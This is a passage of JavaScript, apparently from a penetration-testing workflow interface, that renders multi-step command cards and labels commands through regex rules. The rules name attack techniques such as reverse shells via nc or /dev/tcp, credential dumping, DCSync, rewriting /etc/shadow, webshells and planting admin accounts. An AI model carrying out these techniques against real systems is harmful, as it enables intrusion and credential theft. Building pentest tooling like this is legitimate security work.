      if (activePos < 0) activePos = 0;
      var totalSteps = seqItems.length;
      var stepK = activePos + 1;
      var stepExecLoc = activeStep.execLocus || activeStep.locus;
      var isLigoloMove = !!(action && (action.id === 'pivot-ligolo' || action.id === 'ligolo-tunnel-pivot'));
      var isBuiltInWinrmXfer = stepExecLoc === 'onhost' && activeStep.tool === 'evil-winrm' && /^\s*(?:upload|download)\s+/i.test(activeStep.runStr || '');
      var isLigoloConsoleActive = isLigoloMove && (activeStep.tool === 'ligolo-ng' || activeStep.stepLabel === 'Start Tunnel');
      var isLigoloRouteActive = isLigoloMove && (activeStep.stepLabel === 'Add Kali Route' || /\bip\s+route\s+(?:add|replace)\b[^\n]*\bdev\s+ligolo\b/i.test(activeStep.runStr || ''));
      var locusText = stepExecLoc === 'onhost'
        ? (isBuiltInWinrmXfer ? 'ON TARGET SHELL (EVIL-WINRM)' : 'ON TARGET SHELL')
        : (isLigoloMove && stepK === 1
          ? 'ON KALI TERMINAL 1'
          : (isLigoloConsoleActive
            ? 'IN LIGOLO CONSOLE (TERMINAL 1)'
            : ((isLigoloRouteActive || (isLigoloMove && stepK === totalSteps))
              ? 'IN NORMAL KALI SHELL (TERMINAL 2 - NOT LIGOLO)'
              : 'ON KALI')));
      var stepPillsHtml = totalSteps > 1
        ? ('<div class="ns-seq-pills" role="group" aria-label="Sequence steps">'
          + seqItems.map(function (it, pos) {
              var on = it === activeStep;
              var pillLabel = (it.ran ? '\u2713 ' : '') + 'Step ' + (pos + 1) + (it.stepLabel ? (': ' + esc(it.stepLabel)) : '');
              return '<button type="button" class="ns-seq-pill' + (on ? ' on' : '') + (it.ran ? ' is-done' : '') + '" data-seq-goto="' + it.index + '" data-action="' + esc(action.id) + '" aria-pressed="' + (on ? 'true' : 'false') + '">' + pillLabel + '</button>';
            }).join('<span class="ns-step-arrow" aria-hidden="true">-&gt;</span>')
          + '</div>')
        : '';
      var nextUntriedPos = -1;
      for (var np = activePos + 1; np < seqItems.length; np++) {
        if (!seqItems[np].ran) { nextUntriedPos = np; break; }
      }
      if (nextUntriedPos < 0 && activePos + 1 < seqItems.length) nextUntriedPos = activePos + 1;
      var nextStepBtn = (nextUntriedPos >= 0)
        ? ('<button type="button" class="btn-ghost ns-seq-next-btn" data-seq-next="' + seqItems[nextUntriedPos].index + '" data-action="' + esc(action.id) + '">'
          + (seqItems[nextUntriedPos].stepLabel
            ? ('Step ' + stepK + ' Running -&gt; Step ' + (nextUntriedPos + 1) + ': ' + esc(seqItems[nextUntriedPos].stepLabel))
            : ('Step ' + stepK + ' Running -&gt; Show Step ' + (nextUntriedPos + 1)))
          + '</button>')
        : '';
      rows += '<div class="ns-seq-stepper">'
        + '<div class="ns-seq-bar">'
        + '<span class="ns-seq-badge is-' + esc(stepExecLoc) + '">STEP ' + stepK + ' OF ' + totalSteps + ' · ' + locusText + '</span>'
        + stepPillsHtml
        + nextStepBtn
        + '</div>'
        + activeStep.html;
      var restSeq = stepperItems.filter(function (it) { return it !== activeStep; });
      if (restSeq.length) {
        var peekLbl = 'Show all ' + totalSteps + ' steps' + (seqAlts.length ? (' (+ ' + seqAlts.length + ' optional)') : '');
        rows += '<div class="ns-focus-alts">'
          + nsDrawerHtml('seq', peekLbl, restSeq.map(function (it) { return it.html; }).join(''), restSeq.some(function (it) { return it.isLead; }), 'ns-seq-peek')
          + '</div>';
      }
      if (spansBoth) {
        var otherHiddenItems = items.filter(function (it) { return it.hidden; });
        if (otherHiddenItems.length) rows += otherHiddenItems.map(function (it) { return it.html; }).join('');
      }
      rows += '</div>';
    } else if (flagSteps.length) {
      var pairedAlts = items.filter(function (it) {
        if (it.hidden || it.locus !== 'onhost' || flagSteps.indexOf(it) >= 0) return false;
        if (noLinuxSshCreds && it.execLocus === 'remote' && (it.tool === 'ssh' || /\bssh\b/i.test(it.runStr || ''))) return false;
        if (isRootFlagCard && localFlagAlreadyDone && _isLocalOnlyFlagStep(it)) return false;
        return true;
      });
      var allowSelIdxFirst = !!((nsSel && nsSel.id === action.id && nsSel.userCmd) || (pairedStep1 && selIdx === pairedStep1.index && !pairedStep1.settledStep && !pairedStep1.ran));
      var activeFlagStep = (userPickedThisFlagCmd ? flagSteps.filter(function (st) { return st.index === selIdx; })[0] : null)
        || (pairedStep1 && !pairedStep1.settledStep && !pairedStep1.ran ? pairedStep1 : null)
        || (allowSelIdxFirst ? flagSteps.filter(function (st) { return st.index === selIdx; })[0] : null)
        || flagSteps.filter(function (st) { return !st.settledStep && !st.ran; })[0]
        || flagSteps[0];
      var activeFlagHtml = activeFlagStep.html;
      if (activeFlagHtml.indexOf('ns-cmd active') < 0) {
        activeFlagHtml = activeFlagHtml.replace('class="ns-cmd', 'class="ns-cmd active');
      }
      function flagStepPillLabel(st, pos) {
        if (st === pairedStep1 || st.execLocus === 'remote') {
          return 'Step ' + (pos + 1) + ': Open Shell' + (st.tool ? (' (' + st.tool + ')') : '');
        }
        var cObj = (action.commands && action.commands[st.index]) || {};
        var sb = cObj.settled_by || [];
        var isRootFlagStep = sb.indexOf('objective.root_flag') >= 0 || (/proof\.txt|root\.txt/i.test(st.runStr) && !/local\.txt|user\.txt/i.test(st.runStr));
        var isLocalFlagStep = sb.indexOf('objective.local_flag') >= 0 || (/local\.txt|user\.txt/i.test(st.runStr) && !/proof\.txt|root\.txt/i.test(st.runStr));
        if (isRootFlagStep) return 'Step ' + (pos + 1) + ': Proof Flag';
        if (isLocalFlagStep) return 'Step ' + (pos + 1) + ': User Flag';
        return 'Step ' + (pos + 1);
      }
      if (flagSteps.length === 1) {
        rows = activeFlagHtml;
        if (pairedAlts.length) {
          var singleAltHtml = pairedAlts.map(function (it) { return it.html.replace(/\bns-cmd active\b/g, 'ns-cmd'); }).join('');
          var singleAltLbl = 'Show ' + pairedAlts.length + (pairedAlts.length === 1 ? ' Alternate Way' : ' Alternate Ways');
          rows += '<div class="ns-focus-alts">'
            + nsDrawerHtml('paired-alts', singleAltLbl, singleAltHtml, false)
            + '</div>';
        }
      } else {
        var fPos = flagSteps.indexOf(activeFlagStep);
        if (fPos < 0) fPos = 0;
        var fExec = activeFlagStep.execLocus || activeFlagStep.locus || 'onhost';
        var fBadgeTxt = 'STEP ' + (fPos + 1) + ' OF ' + flagSteps.length + ' · ' + (fExec === 'remote' ? 'FROM KALI' : 'ON TARGET SHELL');
        var fPillsHtml = '<div class="ns-seq-pills" role="group" aria-label="Flag capture steps">'
          + flagSteps.map(function (st, sp) {
              var on = (st === activeFlagStep);
              var done = !!(st.settledStep || st.ran);
              var pText = flagStepPillLabel(st, sp);
              return '<button type="button" class="ns-seq-pill' + (on ? ' on' : '') + (done ? ' is-done' : '') + '"'
                + ' data-method-goto="' + esc(String(st.index)) + '" data-action="' + esc(action.id) + '" aria-pressed="' + (on ? 'true' : 'false') + '" title="' + U.attr('Click to view ' + pText) + '">'
                + (done ? '\u2713 ' : '') + esc(pText) + '</button>';
            }).join('<span class="ns-step-arrow" aria-hidden="true">-&gt;</span>')
          + '</div>';
        var fNextHtml = '';
        if (fPos + 1 < flagSteps.length) {
          var fNextIdx = flagSteps[fPos + 1].index;
          fNextHtml = '<button type="button" class="btn-ghost ns-seq-next-btn" data-method-goto="' + esc(String(fNextIdx)) + '" data-action="' + esc(action.id) + '">Next -&gt; Step ' + (fPos + 2) + '</button>';
        }
        var restFlagItems = flagSteps.filter(function (it) { return it !== activeFlagStep; }).concat(pairedAlts);
        var restFlagHtml = restFlagItems.map(function (it) { return it.html.replace(/\bns-cmd active\b/g, 'ns-cmd'); }).join('');
        var fDrawerLbl = 'Show all ' + flagSteps.length + ' steps' + (pairedAlts.length ? (' (+ ' + pairedAlts.length + ' alternate)') : '');
        rows = '<div class="ns-method-stepper' + (pairedStep1 ? ' ns-flag-two-step' : '') + '">'
          + '<div class="ns-seq-bar ns-method-step-bar">'
          + '<span class="ns-seq-badge is-' + esc(fExec) + '">' + fBadgeTxt + '</span>'
          + fPillsHtml
          + fNextHtml
          + '</div>'
          + activeFlagHtml
          + (restFlagItems.length
            ? ('<div class="ns-focus-alts">'
              + nsDrawerHtml('flag-steps', fDrawerLbl, restFlagHtml, false, 'ns-seq-peek')
              + '</div>')
            : '')
          + '</div>';
      }
    } else {
      var visItems = items.filter(function (it) { return !it.hidden; });
      var methods = [];
      var methodByKey = {};
      function resolveActiveStagePortForItem(it) {
        if (eng && eng.ui && eng.ui.stagingPortByAction && action && action.id && eng.ui.stagingPortByAction[action.id]) {
          return String(eng.ui.stagingPortByAction[action.id]).trim();
        }
        var rStr = String((it && it.runStr) || '');
        var pm = /\bhttp\.server\s+(\d{1,5})\b|https?:\/\/[^:\/\s]+:(\d{1,5})\//i.exec(rStr);
        if (pm) return pm[1] || pm[2];
        if (OBOL.command && typeof OBOL.command.resolveStagingHttpState === 'function') {
          var stInfo = OBOL.command.resolveStagingHttpState(eng, facts, params, { action: action, command: (it && it.rawRun) || rStr, target: cardTargetIp });
          if (stInfo && stInfo.port) return String(stInfo.port);
        }
        return '8000';
      }
      var SHELL_VARIANT_RULES = [
        [/PrintSpoofer/i, 'PrintSpoofer'],
        [/GodPotato/i, 'GodPotato'],
        [/JuicyPotato/i, 'JuicyPotato'],
        [/DomainPasswordSpray/i, 'DomainPasswordSpray'],
        [/SharpGPOAbuse/i, 'SharpGPOAbuse'],
        [/Azure-AD-Connect/i, 'Azure AD Connect'],
        [/comsvcs\.dll|MiniDump/i, 'comsvcs MiniDump'],
        [/PSReadLine/i, 'PSReadLine history'],
        [/LanguageMode/i, 'PS LanguageMode'],
        [/Get-MpComputerStatus/i, 'Defender status'],
        [/Get-MpPreference/i, 'Defender exclusions'],
        [/Get-AppLockerPolicy/i, 'AppLocker policy'],
        [/isDeleted\s+-eq/i, 'AD Deleted Objects'],
        [/Get-ADServiceAccount/i, 'gMSA query'],
        [/Import-Clixml/i, 'Import-Clixml'],
        [/Enter-PSSession/i, 'Enter-PSSession'],
        [/Get-Item\b.*-Stream\b/i, 'PS ADS list'],
        [/Get-Content\b.*-Stream\b/i, 'PS ADS read'],
        [/Get-ChildItem\b/i, 'PS flag search'],
        [/cmdkey\s+\/list/i, 'cmdkey /list'],
        [/PuTTY\\Sessions/i, 'PuTTY sessions'],
        [/WinSCP\s+2\\Sessions/i, 'WinSCP sessions'],
        [/Winlogon/i, 'Winlogon autologon'],
        [/unattend|sysprep/i, 'unattend / sysprep'],
        [/mRemoteNG/i, 'mRemoteNG / .rdp'],
        [/Chrome\\User.*Login/i, 'Chrome logins'],
        [/Microsoft\\Credentials/i, 'DPAPI creds dir'],
        [/windows\.old/i, 'locate windows.old'],
        [/HarddiskVolumeShadowCopy/i, 'ShadowCopy hives'],
        [/nltest\s+\/domain_trusts/i, 'nltest trusts'],
        [/wesng\b/i, 'wesng'],
        [/windows-exploit-suggester\.py/i, 'exploit-suggester.py'],
        [/^ls\s+-la\s+\/etc\/shadow\b/i, 'inspect /etc/shadow'],
        [/sudoers\.d/i, 'write sudoers.d'],
        [/\/etc\/shadow\b/i, 'rewrite /etc/shadow'],
        [/\bsudo\s+-l\b/i, 'sudo -l'],
        [/\bsudo\s+su\b/i, 'sudo su'],
        [/\bsudo\s+systemctl\b/i, 'sudo systemctl'],
        [/\bsudo\s+\{\{binary\}\}/i, 'sudo GTFOBins'],
        [/\bgetcap\b/i, 'getcap -r /'],
        [/\btcpdump\b/i, 'tcpdump capture'],
        [/\bgcc\s+exploit\.c/i, 'compile + run'],
        [/\breadelf\b/i, 'readelf rpath'],
        [/\bfile\s+.*ldd\b/i, 'file + ldd'],
        [/find\s+\/\s+-perm\s+-4000/i, 'find SUID'],
        [/^echo\b.*\/tmp\/.*export\s+PATH=/i, 'plant PATH binary'],
        [/^\{\{suid_bin\}\}/i, 'trigger SUID'],
        [/^\{\{exploit_binary\}\}/i, 'run exploit'],
        [/\bwc\s+-l\b.*\bsort\s+-u\b|\bsort\s+-u\b.*\bwc\s+-l\b/i, 'dedupe hashes'],
        [/awk\s+'\{print\s+\$5\}'/i, 'extract userlist'],
        [/grep\s+VALID/i, 'save VALID users'],
        [/jq\s+-r/i, 'jq filter spider'],
        [/grep\s+-rhoE/i, 'grep JS endpoints'],
        [/head\s+-n\s+80/i, 'head -n 80'],
        [/^dir\s+\/r\b/i, 'dir /r (ADS)'],
        [/^net\s+group\b[^\r\n]*\/add\b/i, 'net group /add'],
        [/^net\s+group\b[^\r\n]*\/domain\b/i, 'net group /domain'],
        [/^net\s+group\b/i, 'net group'],
        [/^sudo\s+-n\s+-l\b/i, 'shell enum'],
        [/^watch\s+-n1\b/i, 'watch ps aux'],
        [/\.ssh\/authorized_keys/i, 'persist SSH key'],
        [/\/dev\/tcp\//i, 'probe egress ports'],
        [/^echo\b.*TWO accounts/i, 'IDOR setup note'],
        [/ysoserial\.jar/i, 'ysoserial chains'],
        [/helper\.sh/i, 'hijack helper.sh'],
        [/GetCurrentDomain/i, 'PS GetCurrentDomain'],
        [/distinguishedName/i, 'PS BaseDN'],
        [/805306368/i, 'PS LDAP users'],
        [/objectclass=group/i, 'PS LDAP groups'],
        [/servicePrincipalName/i, 'PS LDAP SPNs']
      ];
      var CURL_VARIANT_RULES = [
        [/ORDER\s+BY/i, 'curl (ORDER BY)'],
        [/@@version|database\(\)/i, 'curl (DB info)'],
        [/group_concat/i, 'curl (dump rows)'],
        [/LOAD_FILE/i, 'curl (LOAD_FILE)'],
        [/UNION\s+SELECT/i, 'curl (UNION cols)'],
        [/SLEEP\(/i, 'curl (time-blind)'],
        [/169\.254\.169\.254/, 'curl (metadata)'],
        [/127\.0\.0\.1:8080/, 'curl (:8080)'],
        [/127\.0\.0\.1/, 'curl (localhost)'],
        [/cmd=/i, 'curl (CMDi)'],
        [/password\[\]=/i, 'curl (auth bypass)'],
        [/application\/json/i, 'curl (JSON)'],
        [/database=queues;id;/i, 'curl (PoC id)'],
        [/database=queues;.*(?:mkfifo|nc|bash)/i, 'curl (rev shell)'],
        [/services\/server\/info/i, 'curl (server info)'],
        [/services\/apps\/local/i, 'curl (upload app)'],
        [/upload|Manage Apps/i, 'curl (upload note)']
      ];
      function firstMatchingRule(rules, str) {
        for (var ri = 0; ri < rules.length; ri++) {
          if (rules[ri][0].test(str)) return rules[ri][1];
        }
        return '';
      }
      function deriveCmdShortLabel(it) {
        if (!it) return '';
        if (it.index === -1) return 'Batch Sweep';
        var rStr = String(it.runStr || it.rawRun || '').trim();
        var tl = String(it.tool || '').toLowerCase();
        var cleanCmd = rStr
          .replace(/^(?:export\s+[A-Z0-9_]+=[^\s;]+\s*(?:&&|;)\s*)+/i, '')
          .replace(/^(?:mkdir\s+-p\s+\S+\s*&&\s*)/i, '')
          .replace(/^(?:(?:KRB5CCNAME|TMPDIR)=[^\s]+\s+)+/i, '')
          .replace(/^faketime\s+(?:-f\s+(?:'[^']*'|"[^"]*"|\S+)|"(?:[^"\\]|\\.)*")\s+/i, '')
          .trim();
        var firstCmd = cleanCmd.split(/\s*(?:&&|\|\||;)\s*/)[0].trim();

        if (tl === 'nxc' || tl === 'netexec') {
          var src = /\bn(?:xc|etexec)\b/i.test(firstCmd) ? firstCmd : rStr;
          var pm = /\bn(?:xc|etexec)\s+(smb|ldap|winrm|mssql|rdp|ftp|ssh|wmi|vnc|nfs)\b/i.exec(src);
          var proto = pm ? pm[1].toLowerCase() : '';
          if (/\s--sam\b/i.test(src) && /\s--lsa\b/i.test(src)) return 'nxc ' + (proto ? proto + ' ' : '') + '--sam --lsa';
          var mm = /\s-M\s+([a-z0-9_-]+)/i.exec(src);
          if (mm) return 'nxc ' + (proto ? proto + ' ' : '') + mm[1];
          var fm = /\s(--(?:ntds|rid-brute|pass-pol|asreproast|kerberoasting|bloodhound|gmsa|admin-count|trusted-for-delegation|spider|screenshot|put-file|sam|lsa|users|groups|query))\b/i.exec(src);
          if (fm) return 'nxc ' + (proto ? proto + ' ' : '') + fm[1].toLowerCase();
          if (/\s-X\s/.test(src)) return 'nxc ' + (proto || '') + ' (PS)';
          if (/\s-x\s/.test(src)) return 'nxc ' + (proto || '') + ' (cmd)';
          if (/(?:\s-H\s|\s--hashes\b)/.test(src)) return 'nxc ' + (proto ? proto + ' ' : '') + '(PTH)';
          if (/\s-u\s*(?:''|"")\s+-p\s*(?:''|"")/.test(src)) return 'nxc ' + (proto ? proto + ' ' : '') + '(null auth)';
          return proto ? ('nxc ' + proto) : 'nxc';
        }
        if (tl === 'nmap') {
          if (/--script\s+vuln\b/i.test(rStr)) return 'Full --script vuln';
          if (/--script\b/i.test(rStr)) return 'Targeted NSE';
          if (/\s-sU\b/.test(rStr)) return 'UDP Scan';
          if (/\s-p-\b/.test(rStr)) return 'nmap (-p-)';
          if (/--version-all\b/i.test(rStr)) return 'nmap (--version-all)';
          if (/\s-A\b/.test(rStr)) return 'nmap (-A)';
          if (/--top-ports\b/i.test(rStr)) return /\s-s[CV]/.test(rStr) ? 'nmap (-sC -sV)' : 'nmap (top ports)';
          if (/\s-F\b/.test(rStr)) return 'nmap (-F)';
          return 'nmap';
        }
        if (tl.indexOf('impacket') === 0) {
          var shortImp = String(it.tool || '').replace(/^impacket-/i, '');
          if (/-just-dc-user\b/i.test(rStr)) return shortImp + ' (user)';
          if (/-just-dc\b/i.test(rStr)) return shortImp + ' (DCSync)';
          if (/\bLOCAL\s*$/i.test(rStr)) return shortImp + ' (local)';
          if (/-usersfile\b/i.test(rStr)) return shortImp + ' (list)';
          if (/-no-preauth\b/i.test(rStr)) return shortImp + ' (no-preauth)';
          if (tl === 'impacket-dpapi') {
            var dpm = /\bimpacket-dpapi\s+([a-z0-9_-]+)/i.exec(rStr);
            if (dpm) return 'dpapi ' + dpm[1].toLowerCase();
          }
          var rm = /-rights\s+([A-Za-z0-9_-]+)/i.exec(rStr);
          if (rm) return shortImp + ' (' + rm[1] + ')';
          if (/-hashes\b/i.test(rStr)) return shortImp + ' (PTH)';
          if (/\s-k\b/.test(rStr)) return shortImp + ' (Kerberos)';
          return shortImp;
        }
        if (tl === 'evil-winrm') {
          var dl = /^(?:download|upload)\s+(\S+)/i.exec(cleanCmd);
          if (dl) return dl[0].slice(0, 28);
          if (/\s-H\s/.test(rStr)) return 'evil-winrm (PTH)';
          if (/\s-c\s/.test(rStr) && /\s-k\s/.test(rStr)) return 'evil-winrm (cert)';
          if (/\s-r\s/.test(rStr)) return 'evil-winrm (Kerberos)';
          if (/\bTest-Path\b/i.test(rStr)) return 'evil-winrm (script)';
          return 'evil-winrm';
        }
        if (tl === 'ssh' && /\s-i\s/.test(rStr)) return 'ssh (key)';
        if (tl === 'certipy') {
          var cm = /\bcertipy\s+(find|req|auth|account|ca|template|shadow|forge|relay)\b/i.exec(firstCmd);
          if (cm) {
            var sub = cm[1].toLowerCase();
            if (sub === 'req') {
              if (/-template\s+SubCA\b/i.test(rStr)) return 'certipy req (SubCA)';
              if (/-on-behalf-of\b/i.test(rStr)) return 'certipy req (ESC3)';
              if (/-retrieve\b/i.test(rStr)) return 'certipy req -retrieve';
              if (/-upn\s+'administrator@/i.test(rStr)) return 'certipy req (ESC1 alt)';
              if (/-upn\b/i.test(rStr)) return 'certipy req (ESC1)';
            }
            if (sub === 'template') {
              if (/-write-default-configuration\b/i.test(rStr)) return 'certipy template -write-default';
              if (/-configuration\b/i.test(rStr)) return 'certipy template -configuration';
              if (/-save-old\b/i.test(rStr)) return 'certipy template -save-old';
            }
            if (sub === 'ca') {
              var cflag = /\s-(add-officer|enable-template|issue-request)\b/i.exec(rStr);
              if (cflag) return 'certipy ca -' + cflag[1].toLowerCase();
            }
            if (sub === 'auth' && /\s-username\s+administrator\b/i.test(rStr)) return 'certipy auth (admin)';
            return 'certipy ' + sub;
          }
        }
        if (tl === 'bloodyad') {
          var bm = /\bbloodyAD\b.*\s(get|add|set|remove)\s+([a-zA-Z0-9_-]+)/i.exec(firstCmd);
          if (bm) return 'bloodyAD ' + bm[1].toLowerCase() + ' ' + bm[2] + (/^for\s+/i.test(firstCmd) ? ' (all)' : '');
        }
        if (tl === 'rubeus') {
          var rum = /\bRubeus\.exe\s+(asreproast|kerberoast|asktgt|ptt|monitor|tgtdeleg|s4u|createnetonly)\b/i.exec(rStr);
          if (rum) return 'Rubeus ' + rum[1].toLowerCase();
        }
        if (tl === 'ldapsearch') {
          if (/\bnamingcontexts\b/i.test(rStr)) return 'ldapsearch (base)';
          if (/objectClass=user/i.test(rStr)) return 'ldapsearch (users)';
          if (/objectClass=group/i.test(rStr)) return 'ldapsearch (groups)';
          if (/\s-D\s/.test(rStr)) return 'ldapsearch (auth)';
          return 'ldapsearch';
        }
        if (tl === 'windapsearch') {
          if (/\s-U\b/.test(rStr)) return 'windapsearch -U';
          if (/--custom\b/i.test(rStr)) return 'windapsearch --custom';
        }
        if (tl === 'sccmhunter') {
          var sm = /\bsccmhunter(?:\.py)?\s+(find|smb|http|ldap|mssql|admin|show)\b/i.exec(rStr);
          if (sm) return 'sccmhunter ' + sm[1].toLowerCase();
        }
        if (tl === 'sharpsccm') {
          var scm = /\bSharpSCCM(?:\.exe)?\s+(get|invoke|exec|local)\s+([a-z0-9_-]+)/i.exec(rStr);
          if (scm) return 'SharpSCCM ' + scm[1].toLowerCase() + ' ' + scm[2].toLowerCase();
        }
        if (tl === 'dnstool') {
          if (/-r\s+'?\*/.test(rStr)) return 'dnstool (wildcard)';
          var dm = /-r\s+([A-Za-z0-9_.*-]+)/.exec(rStr);
          if (dm) return 'dnstool (' + dm[1] + ')';
        }
        if (tl === 'pywhisker') {
          var pwm = /--action\s+([a-z0-9_-]+)/i.exec(rStr);
          if (pwm) return 'pywhisker (' + pwm[1] + ')';
        }
        if (tl === 'oledump' && /\s-s\s/.test(rStr)) return 'oledump (stream)';
        if (tl === 'ajpshooter.py' || tl === 'ajpshooter') {
          var ajm = /\s(read|eval)\s*$/i.exec(rStr);
          if (ajm) return 'ajpShooter (' + ajm[1].toLowerCase() + ')';
        }
        if (tl === 'hashcat') {
          var hm = /\s-m\s+(\d+)/.exec(rStr);
          if (/--show\b/i.test(rStr)) return hm ? ('hashcat -m ' + hm[1] + ' --show') : 'hashcat --show';
          if (hm) return 'hashcat -m ' + hm[1] + (/\s-D\s+1\b/.test(rStr) ? ' (CPU)' : '');
          if (/\s-D\s+1\b/.test(rStr)) return 'hashcat (CPU)';
        }
        if (tl === 'john') {
          var jfm = /--format=([A-Za-z0-9_-]+)/i.exec(rStr);
          if (jfm) return 'john (' + jfm[1] + ')';
          if (/--show\b/i.test(rStr)) return 'john --show';
          if (/--list=formats\b/i.test(rStr)) return 'john --list';
        }
        if (tl === 'smbclient') {
          if (/\s-N\b/.test(rStr) && /\bmget\b/i.test(rStr)) return 'smbclient (anon mget)';
          if (/\s-N\b/.test(rStr)) return 'smbclient (anon)';
          if (/\s-U\b/.test(rStr)) return 'smbclient (auth)';
        }
        if (tl === 'mysql') {
          if (/--password=\s/.test(rStr)) return 'mysql (empty pw)';
          if (/mysql\.user/i.test(rStr) && /SHOW\s+DATABASES/i.test(rStr)) return 'mysql (SQL query)';
          if (/mysql\.user/i.test(rStr)) return 'mysql (mysql.user)';
          if (/FROM\s+users/i.test(rStr)) return 'mysql (users table)';
          if (/SHOW\s+DATABASES/i.test(rStr)) return 'mysql (DBs)';
          if (/SELECT\s+version/i.test(rStr)) return 'mysql (version)';
        }
        if (tl === 'redis-cli') {
          if (/\bMODULE\s+LOAD\b/i.test(rStr)) return 'redis-cli MODULE LOAD';
          if (/authorized_keys/i.test(rStr)) return 'redis-cli (SSH key)';
          if (/\.php\b/i.test(rStr)) return 'redis-cli (webshell)';
          if (/\binfo\s*$/i.test(rStr)) return 'redis-cli info';
        }
        if (tl === 'certutil') {
          if (/-urlcache\b/i.test(rStr)) return 'certutil (download)';
          if (/-encode\b/i.test(rStr)) return 'certutil -encode';
          if (/-decode\b/i.test(rStr)) return 'certutil -decode';
        }
        if (tl === 'curl') {
          var curlMatch = firstMatchingRule(CURL_VARIANT_RULES, rStr);
          if (curlMatch) return curlMatch;
        }
        if (tl === 'powerview' || /PowerView\.ps1/i.test(rStr)) {
          var pv = /\b((?:Get|Find|Invoke|Set|Add|Convert)-(?:Net|Domain|Object|Share|Local|Sid)[A-Za-z0-9]+)\b/.exec(rStr);
          if (pv) {
            if (pv[1] === 'Get-DomainObjectAcl' && /Domain Admins/i.test(rStr)) return 'Get-DomainObjectAcl (DA)';
            if (pv[1] === 'Get-DomainObjectAcl' && /\{\{user\}\}/i.test(rStr)) return 'Get-DomainObjectAcl (user)';
            if (pv[1] === 'Get-NetUser' && /\s-SPN\b/i.test(rStr)) return 'Get-NetUser -SPN';
            if (pv[1] === 'Get-ObjectAcl' && /\{\{group\}\}/i.test(rStr)) return 'Get-ObjectAcl (group)';
            if (pv[1] === 'Get-ObjectAcl' && /\{\{user\}\}/i.test(rStr)) return 'Get-ObjectAcl (user)';
            if (pv[1] === 'Get-NetDomain' && /\bIEX\b/i.test(rStr)) return 'Get-NetDomain (IEX)';
            return pv[1];
          }
        }
        if (tl === 'runascs.exe') return /^curl\.exe\b/i.test(cleanCmd) ? 'Stage + RunasCs' : 'RunasCs.exe';
        if (tl === 'ligolo-agent') return /\bagent\.exe\b/i.test(rStr) ? 'ligolo-agent (Win)' : 'ligolo-agent (Linux)';
        if (tl === 'finger') return /\bfinger\s+root@/i.test(rStr) ? 'finger (root)' : 'finger (all)';
        if (tl === 'python' || tl === 'python3' || tl === 'pymongo' || /^python3?\b/i.test(cleanCmd)) {
          var pym = /\b([A-Za-z0-9_.-]+\.py)\b/.exec(rStr);
          if (pym) return pym[1];
          if (tl === 'pymongo') {
            if (/list_database_names/i.test(rStr)) return 'pymongo (list DBs)';
            if (/list_collection_names/i.test(rStr)) return 'pymongo (dump docs)';
          }
          if (/algorithm=['"]none['"]/i.test(rStr)) return 'python3 (JWT alg=none)';
          if (/jwt\.encode/i.test(rStr)) return 'python3 (JWT sign)';
          if (/setuid\(0\)/i.test(rStr)) return 'python3 (setuid)';
          if (/create_connection/i.test(rStr)) return 'python3 (banner)';
          if (/inject\.sql|http\.server/i.test(rStr)) return 'python3 (SQL server)';
        }
        if (tl === 'sh' || tl === 'bash' || tl === 'cmd' || tl === 'powershell' || !tl) {
          var shMatch = firstMatchingRule(SHELL_VARIANT_RULES, firstCmd) || firstMatchingRule(SHELL_VARIANT_RULES, rStr);
          if (shMatch) return shMatch;
          if (/runas\s+\/savecred/i.test(rStr)) return /net\s+localgroup/i.test(rStr) ? 'runas (add admin)' : 'runas (rev shell)';
          if (/\bsysteminfo\b/i.test(rStr) && !/whoami/i.test(rStr)) return 'systeminfo';
          if (/\buname\s+-a\b/i.test(rStr) && /os-release/i.test(rStr)) return 'uname + os-release';
          if (/^uname\s+-a/i.test(cleanCmd)) return 'uname -a';
          if (/^whoami\b.*\bsysteminfo\b/i.test(cleanCmd)) return 'whoami + systeminfo';
          if (/^(?:cmd\s+\/c\s+"?)?whoami\b/i.test(cleanCmd)) {
            var hasLocal = /flag_path_local|local\.txt|user\.txt/i.test(rStr);
            var hasRoot = /flag_path_root|proof\.txt|root\.txt/i.test(rStr);
            var isSweep = /for\s+\/f\b|\bfind\s+\//i.test(rStr);
            var pfx = /^cmd\s+\/c\b/i.test(cleanCmd) ? 'cmd' : 'shell';
            if (hasLocal && hasRoot) return pfx + (isSweep ? ' (sweep both)' : ' (both flags)');
            if (hasRoot) return pfx + (isSweep ? ' (sweep root)' : ' (root flag)');
            if (hasLocal) return pfx + (isSweep ? ' (sweep user)' : ' (user flag)');
            return 'whoami';
          }
          if (/^cmd\s+\/c\b.*for\s+\/f\b/i.test(cleanCmd)) return /proof\.txt|root\.txt/i.test(rStr) ? 'cmd (find root)' : 'cmd (find user)';
          if (/^impacket-/i.test(cleanCmd)) return cleanCmd.split(/\s+/)[0] + ' (Kerberos)';
          if (/powershell\s+-ep\s+bypass/i.test(cleanCmd)) return 'powershell -ep bypass';
          if (/powershell\b/i.test(cleanCmd)) return 'powershell';
          if (/curl\b/i.test(cleanCmd)) return 'curl';
          var fTok = /^([A-Za-z0-9_.\\/-]+)/.exec(cleanCmd);
          if (fTok && fTok[1] && fTok[1].length <= 24) return fTok[1].replace(/^\.\//, '');
        }
        return it.tool || '';
      }
      function resolveVariantPillLabels(mSteps, isMultiStepSeq) {
        var baseLabels = mSteps.map(function (st, sp) {
          var sLbl = st.stepLabel ? String(st.stepLabel).replace(/\{\{(?:http_port|lhttp_port|stage_port)(?:\|[^}]*)?\}\}/g, function () { return resolveActiveStagePortForItem(st); }) : '';
          if (isMultiStepSeq) return sLbl || ('Step ' + (sp + 1));
          return sLbl || deriveCmdShortLabel(st) || ('Variant ' + (sp + 1));
        });
        var counts = {};
        baseLabels.forEach(function (lbl) { counts[lbl] = (counts[lbl] || 0) + 1; });
        var out = baseLabels.slice();
        Object.keys(counts).forEach(function (lbl) {
          if (counts[lbl] <= 1) return;
          var idxs = [];
          for (var i = 0; i < out.length; i++) { if (out[i] === lbl) idxs.push(i); }
          var cands = idxs.map(function (idx) {
            var st = mSteps[idx];
            var r = String(st.runStr || st.rawRun || '');
            var tag = '';
            if (/net\s+user\s+(?:hackerman|obol_supp)\b/i.test(r)) tag = '(hackerman)';
            else if (/net\s+localgroup\s+administrators\b/i.test(r)) tag = '(promote)';
            else if (/\{\{dauser\}\}|\{\{dahash\}\}/i.test(r)) tag = '(DA)';
            else if (/\{\{flag_path_root\}\}|proof\.txt|root\.txt/i.test(r) && !/\{\{flag_path_local\}\}|local\.txt|user\.txt/i.test(r)) tag = '(root)';
            else if (/\{\{flag_path_local\}\}|local\.txt|user\.txt/i.test(r) && !/\{\{flag_path_root\}\}|proof\.txt|root\.txt/i.test(r)) tag = '(user)';
